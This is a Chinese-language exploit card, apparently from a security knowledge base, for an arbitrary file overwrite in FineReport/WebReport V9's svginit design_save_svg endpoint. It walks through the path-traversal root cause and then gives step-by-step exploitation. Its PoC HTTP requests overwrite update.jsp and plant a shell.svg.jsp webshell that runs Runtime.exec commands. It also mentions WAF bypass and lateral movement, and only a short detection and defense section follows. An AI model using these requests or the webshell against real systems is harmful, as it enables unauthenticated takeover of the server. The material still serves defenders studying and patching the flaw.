---
id: web-java-component-finereport-svginit-chartsavesvg-filepath-traversal-webshell
title: 帆软 FineReport V9 svginit 任意文件覆盖：ChartSaveSvgAction 把 filePath 中 chartmapsvg 之后的内容拼到 WEB-INF/assets 并允许 ../，用 __CONTENT__ 覆盖 update.jsp 或写 shell.svg.jsp
type: scenario
domain: web
path: web/java/component
technique: finereport-svginit-chartsavesvg-filepath-traversal-overwrite
tags:
- java
- finereport
- webreport
- arbitrary-file-write
- path-traversal
- webshell
- svg
- hvv
cve: []
severity: critical
confidence: high
affected_versions: WebReport V9（原文标注）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:48:48+08:00'
  notes: 已对照 9077 原文与 img01-09 核对：fr-chart-9.0.jar 的 ChartSvgInitService op=svginit（img01）、ChartSaveSvgAction filePath 从 indexOf("chartmapsvg") 截取拼到 WebReport/WEB-INF/assets/ 后且未过滤 ../、contains(".svg") 则建父目录+FileOutputStream(var4) 写入否则 mkdirs（img02）、HttpClient.getInputStream 读 __CONTENT__/__CHARSET__（img03）、Content-Type application/json 覆盖 update.jsp 后访问回显 hello（img04/05）、冰蝎马连接成功（img06/07）、shell.svg.jsp 创建并 whoami 回显 infiltrator（img08/09）均一致。重要修正：原文截图 payload 实为 filePath=chartmapsvg/../../../update.jsp（三段 ../）与 chartmapsvg/../../../../WebReport/shell.svg.jsp（四段 ../ + WebReport/），原卡少了 ../（写成 ../../ 与 ../../WebReport/），已按截图逐字改正并注明路径上溯关系。affected_versions=WebReport V9（原文标注）与原文「影响范围 WebReport V9」一致，保留。dedup：与既有 FineReport SQLi/反序列化卡入口与 sink 不同，非同一链；dup-scan 无 pair。未复现。
url: /docs/web/java/component/web-java-component-finereport-svginit-chartsavesvg-filepath-traversal-webshell/
draft: false
kb_aliases:
- FineReport V9 任意文件覆盖
- WebReport V9 文件覆盖
- svginit design_save_svg
- ChartSaveSvgAction
- chartmapsvg 路径穿越
- FineReport update.jsp 覆盖
---

## 一句话结论

FineReport（WebReport）V9 的 `op=svginit&cmd=design_save_svg` 接口把 `filePath` 参数中 `chartmapsvg` 之后的子串直接拼接到 `WEB-INF/assets/` 目录后面，未过滤 `../`；若结果包含 `.svg` 就创建文件并把请求体 `__CONTENT__` 的内容写入。攻击者可路径穿越覆盖默认存在的 `update.jsp`/`update1.jsp`，或直接创建 `xxx.svg.jsp` 写入 webshell，从而获取服务器权限。

## 原理

- **入口映射**：`fr-chart-9.0.jar` 中 `com.fr.chart.web.ChartSvgInitService.actionOP()` 返回 `svginit`，`process` 把请求交给 `WebActionsDispatcher`；`cmd=design_save_svg` 分发到 `ChartSaveSvgAction`（`getCMD` 返回 `design_save_svg`）。
- **路径拼接缺陷**：`ChartSaveSvgAction.actionCMD` 中：
  ```java
  String var4 = WebUtils.getHTTPRequestParameter(var1, "filePath");
  String var5 = GeneralContext.getEnvProvider().getPath() + "/" + "assets" + "/";
  var4 = var5 + var4.substring(var4.indexOf("chartmapsvg"));
  ```
  即只把 `chartmapsvg` 及其后的内容拼到 `WEB-INF/assets/` 后，`../` 未被过滤，可以穿越到 Web 根目录或任意可写位置。
- **写文件逻辑**：若拼接后的字符串 `contains(".svg")`，则 `new File(路径)` 并 `FileOutputStream` 写入；否则 `mkdirs()` 创建目录（因此传纯 `.jsp` 路径只会建目录，无法写数据）——但传入**已存在的 jsp 文件**时仍会以文件名创建/覆盖并写入内容。
- **内容来源**：`HttpClient.getInputStream(request)` 读取请求属性 `__CONTENT__`（即 JSON body 中的字段）作为写入字节流，可选 `__CHARSET__` 指定编码；`Content-Type: application/json`，body 形如 `{"__CONTENT__":"..."}`。
- **利用面**：默认安装自带 `update.jsp`/`update1.jsp`，可直接覆盖为 webshell；评论区给出的无损方法是在文件名中加入 `.svg`（如 `shell.svg.jsp`），使 `contains(".svg")` 成立从而新建文件并写入 JSP webshell，再访问该 `.jsp` 执行。
- 该漏洞在 HVV 中被披露，利用者只需能访问 ReportServer 接口，无需登录。

## 触发条件

- 目标为 FineReport/WebReport V9（原文标注 WebReport V9），`ReportServer` 接口可从攻击者网络访问；
- `WEB-INF/assets` 或穿越后的目标路径对应用进程可写；
- 目标存在可覆盖的 JSP（默认 `update.jsp`/`update1.jsp`）或允许创建 `.svg.jsp` 这类可执行文件；
- 应用容器会把 `.jsp` 交给 JSP 引擎解析（常规 Tomcat 等）。

## 利用步骤

1. 确认目标：访问 `/WebReport/ReportServer` 等路径，识别 FineReport V9。
2. 覆盖验证：构造
   `POST /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../update.jsp`
   body `{"__CONTENT__":"hello"}`，Content-Type `application/json`（三段 `../` 从 `WEB-INF/assets/chartmapsvg` 上溯到应用根 `WebReport/`）。
3. 访问 `/WebReport/update.jsp`，若返回 `hello` 说明覆盖成功。
4. 写入 webshell：把 `__CONTENT__` 换为 JSP 一句话/冰蝎马（JSON 中双引号需转义），重新提交覆盖 `update.jsp`。
5. 或用无损方式创建新文件：`filePath=chartmapsvg/../../../../WebReport/shell.svg.jsp`（四段 `../` 到 webapps 后再进 `WebReport/` 应用根），body 写入 `Runtime.getRuntime().exec(request.getParameter("cmd"))` 的回显马；访问 `/WebReport/shell.svg.jsp?cmd=whoami` 验证执行。
6. 连接 webshell / 执行命令，按需提权与横向。

## PoC

```http
POST /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../update.jsp HTTP/1.1
Host: target:8080
Content-Type: application/json
Content-Length: 23

{"__CONTENT__":"hello"}
```

```http
GET /WebReport/update.jsp HTTP/1.1
Host: target:8080

HTTP/1.1 200 OK
hello
```

创建 JSP webshell（原文评论区方法）：

```http
POST /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../../WebReport/shell.svg.jsp HTTP/1.1
Host: target:8080
Content-Type: text/xml; charset=UTF-8
Content-Length: 235

{"__CONTENT__":"<% java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter(\"cmd\")).getInputStream(); ... %>","__CHARSET__":"UTF-8"}
```

```text
http://target:8080/WebReport/shell.svg.jsp?cmd=whoami
→ laptop-...\infiltrator
```

## 变体与关联

- 变体：覆盖 `update1.jsp` 或任意已有可写的 `.jsp`/`.svg` 文件；写入冰蝎/哥斯拉等加密马。
- 变体：若仅能创建目录，可结合其他上传/写文件原语落地；`filePath` 路径长度/编码变形可绕简单 WAF。
- 关联：其他 FineReport 漏洞（反序列化、SQL 注入写马、默认口令等）常与本漏洞形成组合利用；本卡为独立的文件覆盖入口。
- 边界：升级到修复版本、`filePath` 白名单/过滤 `../`、删除默认 update.jsp 后失效；容器非 JSP 或目录不可写时只能建目录。

## 检测与防御

- 检测：访问 `/ReportServer?op=svginit&cmd=design_save_svg` 且 `filePath` 含 `chartmapsvg` 与 `../`；请求体含 `__CONTENT__`；Web 目录出现 `.svg.jsp` 或 `update.jsp` 内容被改写；JSP 进程派生 cmd/powershell。
- 防御：升级 FineReport 到最新版；严格过滤 `filePath`（白名单路径与后缀、拒绝 `../` 与绝对路径）；删除默认 `update.jsp`/`update1.jsp`；Web 目录不可写、JSP 上传目录禁止执行；WAF 拦截 `op=svginit` 异常参数组合。
